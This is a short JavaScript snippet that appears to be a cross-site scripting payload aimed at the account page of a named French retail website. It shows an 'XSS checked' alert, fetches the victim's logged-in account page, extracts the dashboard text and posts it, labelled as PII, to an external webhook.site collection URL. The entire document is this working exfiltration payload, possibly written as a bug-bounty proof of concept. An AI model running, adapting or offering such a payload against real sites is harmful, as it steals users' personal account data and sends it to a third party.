(async function(){
  try {
    alert('XSS checked');

    const resp1 = await fetch('https://www.guerlain.com/fr/fr-fr/account');
    const page = await resp1.text();

    const doc = new DOMParser().parseFromString(page, 'text/html');
    const element = doc.querySelector('.dashboard-content.container');
    const dataToSend = element ? element.textContent.trim() : null;

    await fetch('https://webhook.site/989da46f-43c6-4e2a-8771-993f5b14dec6', {
      method: 'POST',
      mode: 'no-cors',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({ PII: dataToSend })
    });
  } catch (err) {
    console.error('Erreur détectée :', err);
  }
})();
